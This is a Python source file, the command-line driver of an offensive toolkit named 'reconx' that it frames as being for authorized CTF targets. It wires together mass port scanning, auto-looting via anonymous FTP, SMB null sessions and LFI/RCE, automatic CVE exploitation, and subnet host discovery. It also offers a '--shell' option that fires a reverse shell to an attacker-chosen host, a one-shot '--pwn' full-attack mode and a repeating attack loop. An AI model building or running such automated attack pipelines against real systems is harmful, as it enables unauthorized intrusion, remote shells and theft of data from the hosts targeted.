"""cli.py — the pipeline: scan -> fingerprint -> web probe -> loot -> steps -> AI -> export."""
from __future__ import annotations

import argparse
import time
from urllib.parse import urlparse

from . import (config, scanner, web, loot as loot_mod, playbook, ai, farm_export,
               advisor, ui, engine, repl, payloads, report as report_mod,
               memory_store, flags as flags_mod, exploit, exploits_cve,
               discover as discover_mod, kb, report_html)


def _host_only(target: str) -> str:
    if "://" in target:
        return urlparse(target).hostname or target
    return target.split("/", 1)[0].split(":", 1)[0]


def _parse_ports(spec: str):
    if not spec:
        return config.COMMON_PORTS
    out = set()
    for part in spec.split(","):
        part = part.strip()
        if "-" in part:
            a, b = part.split("-", 1)
            out.update(range(int(a), int(b) + 1))
        elif part.isdigit():
            out.add(int(part))
    return sorted(out)


def build_parser():
    p = argparse.ArgumentParser(
        prog="reconx", description="Recon -> triage -> loot -> farm, for authorized CTF targets.")
    p.add_argument("target", nargs="?", default="",
                   help="host/IP/URL, or several comma-separated")
    p.add_argument("--targets", metavar="FILE", default=None,
                   help="file with one target per line (attack many)")
    p.add_argument("--ports", default="", help="e.g. 1-2000 or 22,80,445 (default: top ~114)")
    p.add_argument("--timeout", type=float, default=config.SCAN_TIMEOUT, help="per-port seconds")
    p.add_argument("--workers", type=int, default=config.SCAN_WORKERS,
                   help="async pass-1 concurrency (default 200; retry pass auto-lowers it)")
    p.add_argument("--fast", action="store_true",
                   help="quick sweep: shorter timeout, skip the slow retry pass")
    p.add_argument("--loot", action="store_true", help="auto-grab flag on easy wins (FTP/SMB/LFI/RCE)")
    p.add_argument("--auto", action="store_true",
                   help="auto-enum engine: run real tools, harvest+correlate creds, rank findings")
    p.add_argument("--deep", action="store_true",
                   help="with --auto: also run the slow nmap vuln scripts")
    p.add_argument("--steps", action="store_true", help="print per-port tool suggestions")
    p.add_argument("--ai", action="store_true", help="AI triage of findings (local Ollama)")
    p.add_argument("--export", nargs="?", const="generated_exploits", default=None,
                   metavar="DIR", help="export confirmed web vulns as AegisFarm exploits")
    p.add_argument("--report", metavar="FILE", default=None,
                   help="write a Markdown report of the run")
    p.add_argument("--shell", metavar="LHOST:LPORT", default=None,
                   help="on confirmed command-injection, fire a reverse shell to here")
    p.add_argument("--submit", metavar="CMD", default=None,
                   help="pipe captured flags to this command (farm submitter)")
    p.add_argument("--no-memory", action="store_true",
                   help="don't read/write per-host memory (~/.reconx)")
    p.add_argument("--parallel", type=int, default=0, metavar="N",
                   help="with many targets: scan N hosts at once (default: auto)")
    p.add_argument("--quiet", action="store_true", help="skip the banner")
    p.add_argument("--exploit", action="store_true",
                   help="auto-run scriptable CVE exploits + LFI->RCE (authorized targets)")
    p.add_argument("--html", metavar="FILE", default=None, help="write an HTML report")
    p.add_argument("--discover", metavar="CIDR", default=None,
                   help="find live hosts in a subnet first (e.g. 10.0.0.0/24)")
    p.add_argument("--loop", type=int, default=0, metavar="SEC",
                   help="attack-defense: re-run + re-submit every SEC seconds (Ctrl+C to stop)")
    p.add_argument("--pwn", metavar="YOUR_IP", default=None,
                   help="one-shot: --auto --loot --steps --exploit --shell YOUR_IP:4444 --report")
    return p


BANNER = r"""
  ___ ___  ___ ___  _ __ __  __
 | '_/ -_)/ __/ _ \| '_ \\ \/ /   reconx-kit %s
 |_| \___|\__/\___/|_| |_/>  <    recon -> triage -> loot -> farm
                        /_/\_\\
"""


def _apply_pwn(args):
    """--pwn YOUR_IP = sensible one-shot full attack."""
    if getattr(args, "pwn", None):
        args.auto = True
        args.loot = True
        args.steps = True
        args.exploit = True
        if not args.shell:
            args.shell = f"{args.pwn}:4444"
        if not args.report:
            args.report = "pwn_report.md"
    return args


def run_one(host, args):
    ports = _parse_ports(args.ports)
    t_start = time.time()

    # 0) memory recall — have we seen this host before?
    if not getattr(args, "no_memory", False):
        prior = memory_store.load(host)
        if prior:
            print(ui.dim(memory_store.summary_line(prior)))

    # 1) scan
    mode = "fast" if getattr(args, "fast", False) else "normal"
    print(ui.header(f"# recon {host}  ({len(ports)} ports, {mode}, conc {args.workers})"))
    open_ports = scanner.scan_ports(host, ports, args.timeout, args.workers,
                                    fast=getattr(args, "fast", False))
    if not open_ports:
        print(ui.yellow("  no open ports (host down / firewalled / VPN slow — try --timeout 4)."))
        return
    print(ui.header("# open ports: ") + ui.green(str(open_ports)) + "\n")

    # 2) fingerprint
    services = scanner.fingerprint_all(host, open_ports)
    report = [f"TARGET {host}", "", "OPEN PORTS (all OPEN; services detected, NOT yet exploited):"]
    rep = {"host": host, "ports": [], "web": [], "loot": [], "findings": [], "steps": []}
    http_bases = []
    for port in open_ports:
        svc = services[port]
        tag = "HTTP" if svc.is_http else "tcp "
        extra = svc.server or svc.banner or "(no banner)"
        print(f"  {ui.green(f'{port:5}')}/{ui.blue(tag)}  {extra}")
        report.append(f"  port {port} OPEN [{tag.strip()}] {extra}")
        rep["ports"].append((port, tag.strip(), extra))
        if svc.is_http:
            scheme = "https" if port in (443, 8443) else "http"
            http_bases.append(f"{scheme}://{host}:{port}/")

    # 3) web deep-probe (+ optional farm export)
    web_hits = []
    if http_bases:
        print(ui.header(f"\n# deep-probe {len(http_bases)} HTTP service(s)"))
        for base in http_bases:
            print(ui.dim(f"\n-- {base}"))
            hits = web.probe(base)
            port = urlparse(base).port or (443 if base.startswith("https") else 80)
            for h in hits:
                web_hits.append(h)
                if args.export:
                    fp = farm_export.export(h, port, args.export)
                    if fp:
                        print(ui.green(f"  -> exported farm exploit: {fp}"))
    report.append("")
    report.append("CONFIRMED WEB VULNERABILITIES (proven by scanner):" if web_hits
                  else "CONFIRMED WEB VULNERABILITIES: none")
    for h in web_hits:
        report.append(f"  CONFIRMED {h.cls} at {h.base}{h.path}?{h.param}=")
    rep["web"] = web_hits

    # 3a) wider web: exposed sensitive files (.git/.env/backups/phpinfo...)
    if http_bases:
        print(ui.header("\n# Exposed-file check"))
        extra = []
        for base in http_bases:
            for path, note in web.sensitive(base):
                extra.append((f"{base.rstrip('/')}{path}", note))
        if extra:
            rep.setdefault("loot", [])
            rep["loot"] += [("exposed:" + p, n) for p, n in extra]

    # 3b) semi-auto exploitation: fire a reverse shell through confirmed cmd-injection
    if getattr(args, "shell", None) and web_hits:
        lhost, _, lport = args.shell.partition(":")
        exploit.autoshell(web_hits, lhost, lport or "4444")

    # 3c) auto-exploit: scriptable CVEs + LFI->RCE source disclosure
    if getattr(args, "exploit", False):
        lhost = (args.shell or (args.pwn + ":4444" if getattr(args, "pwn", None) else "")).partition(":")[0]
        lport = (args.shell or "").partition(":")[2] or "4444"
        exploits_cve.run_matching(host, services, lhost or host, lport)
        if web_hits:
            exploit.lfi_to_rce(web_hits, host)

    # 4) loot
    if args.loot:
        print(ui.header("\n# Auto-loot (anonymous/null access + confirmed web vulns)"))
        results = []
        if 21 in open_ports:
            print("  trying FTP anonymous ...");  results += loot_mod.ftp_anon(host)
        if {139, 445} & set(open_ports):
            print("  trying SMB null session ..."); results += loot_mod.smb_null(host)
        for h in web_hits:
            if h.cls in ("lfi", "path_trav", "cmd_inject"):
                print(f"  reading flag paths via {h.cls} ..."); results += loot_mod.web_files(h)
        loot_mod.report(results)
        rep["loot"] = results

    # 5) auto-enum engine (--auto): run tools, harvest+correlate creds, rank
    if args.auto:
        findings, store = engine.auto(host, services, open_ports, web_hits, args.deep)
        engine.report(findings, store)
        rep["findings"] = findings

    # 6) per-port playbook
    if args.steps:
        playbook.report(services, host)
        rep["steps"] = [(p, (services[p].server or services[p].banner or
                             ("HTTP" if services[p].is_http else "")),
                         playbook.steps_for(services[p], host)) for p in sorted(services)]

    # 7) collect + (optionally) submit any flags we captured
    captured = flags_mod.report(host, rep, getattr(args, "submit", None))

    tip = engine.next_step(host, open_ports, web_hits, rep.get("findings", []))

    # report export (markdown + optional HTML)
    if args.report:
        path = report_mod.write(rep, args.report)
        print(ui.green(f"\n# report written: {path}"))
    if getattr(args, "html", None):
        hp = report_html.write(rep, args.html, tip)
        print(ui.green(f"# HTML report written: {hp}"))

    # 8) persist per-host memory
    if not getattr(args, "no_memory", False):
        mp = memory_store.save(host, rep, captured)
        if mp:
            print(ui.dim(f"# memory updated: {mp}"))

    # 9) TL;DR — the single best next move + how long it took
    print(ui.header("\n# ➤ NEXT  ") + ui.bold(tip))
    print(ui.dim(f"  ({len(open_ports)} open ports, {len(web_hits)} web vuln(s), "
                 f"{len(captured)} flag(s) · {time.time() - t_start:.1f}s)"))

    # 6) AI triage
    if args.ai:
        print("\n# AI triage (ranking + next step)\n")
        print(ai.analyze("\n".join(report)))


def _collect_targets(args):
    hosts = []
    if args.target:
        hosts += [t for t in args.target.split(",") if t.strip()]
    if args.targets:
        with open(args.targets) as fh:
            hosts += [ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")]
    return [_host_only(h) for h in hosts]


def main(argv=None):
    import sys
    raw = sys.argv[1:] if argv is None else argv
    # subcommand: `advise <keyword>` — the deterministic advisor (AI replacement)
    if raw and raw[0] == "advise":
        advisor.run(raw[1:])
        return
    # subcommand: `shell` — interactive mode
    if raw and raw[0] in ("shell", "repl", "i"):
        repl.shell()
        return
    # subcommand: `payload <kind> <lhost> [lport]`
    if raw and raw[0] in ("payload", "payloads", "rev"):
        payloads.run(raw[1:])
        return
    # subcommand: `kb [dir]` — dump the offline knowledge base
    if raw and raw[0] in ("kb", "knowledge"):
        kb.run(raw[1:])
        return

    args = build_parser().parse_args(raw)
    _apply_pwn(args)
    from . import __version__
    if not getattr(args, "quiet", False):
        print(ui.cyan(BANNER % __version__))

    hosts = []
    if getattr(args, "discover", None):
        hosts += discover_mod.discover(args.discover)
    hosts += _collect_targets(args)
    # de-dup, keep order
    seen = set(); hosts = [h for h in hosts if not (h in seen or seen.add(h))]
    if not hosts:
        print("no target. usage: run.py <ip> [--auto --loot --steps]  "
              "| run.py --discover 10.0.0.0/24  | run.py advise <topic>")
        return

    # attack-defense loop: keep hitting + resubmitting every N seconds
    if getattr(args, "loop", 0) and args.loop > 0:
        rnd = 0
        try:
            while True:
                rnd += 1
                print(ui.magenta(f"\n{'#'*60}\n# ROUND {rnd}  ({time.strftime('%H:%M:%S')})\n{'#'*60}"))
                _run_targets(hosts, args)
                print(ui.dim(f"\n# round {rnd} done — sleeping {args.loop}s (Ctrl+C to stop)"))
                time.sleep(args.loop)
        except KeyboardInterrupt:
            print(f"\n[stopped after {rnd} round(s)]")
        return

    _run_targets(hosts, args)


def _run_targets(hosts, args):
    if len(hosts) == 1:
        try:
            run_one(hosts[0], args)
        except KeyboardInterrupt:
            print("\n[interrupted]")
        return
    conc = args.parallel if args.parallel > 0 else min(len(hosts), 5)
    print(ui.magenta(f"# {len(hosts)} targets, {conc} at a time\n"))
    _run_many(hosts, args, conc)


def _run_many(hosts, args, conc):
    import io
    from concurrent.futures import ThreadPoolExecutor
    from contextlib import redirect_stdout

    def work(host):
        buf = io.StringIO()
        try:
            with redirect_stdout(buf):
                run_one(host, args)
        except Exception as e:                    # noqa: BLE001
            buf.write(f"[{host}] error: {e.__class__.__name__}\n")
        return host, buf.getvalue()

    with ThreadPoolExecutor(max_workers=conc) as ex:
        for i, (host, out) in enumerate(ex.map(work, hosts), 1):
            print(ui.magenta(f"\n{'='*60}\n# TARGET {i}/{len(hosts)}: {host}\n{'='*60}"))
            print(out)


if __name__ == "__main__":
    main()
